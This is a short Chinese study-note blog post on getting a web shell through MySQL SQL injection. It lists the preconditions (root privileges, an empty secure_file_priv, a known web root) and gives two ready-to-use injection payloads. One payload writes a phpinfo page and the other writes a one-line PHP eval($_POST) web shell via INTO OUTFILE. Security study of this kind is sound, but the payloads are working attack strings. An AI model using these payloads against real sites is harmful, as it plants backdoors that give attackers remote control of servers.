---
title: "SQL注入如何getshell"
description: "MySQL 数据库 getshell 的三个前置条件与实战中的现实情况，以及 into outfile 写木马在允许与不允许两种情形下的写法。"
pubDate: 2026-12-10
category: xuexi-biji
tags: ["SQL注入", "getshell", "into outfile", "secure_file_priv"]
draft: false
---

mysql数据库getshell前置条件：  
1.root数据库权限  
2.安全设置为secure_file_priv=''  
3.知道www的具体目录路径  

实战中：  
1.root看运气  
2.MySQL 5.7.6 之前默认 secure_file_priv=''  
3.目录可以使用工具进行爆破，如sqlmap  

不允许写入木马的情况：
```
?id=-1')) union select 1,'<?php phpinfo();?>',3 into outfile 'C:\\phpstudy_pro\\WWW\\1.php'--+
```

允许写入木马：
 ```
 ?id=-1')) union select 1,'<?php @eval($_POST[123]);?>',3 into outfile 'C:\\phpstudy_pro\\WWW\\2.php'--+
 ```
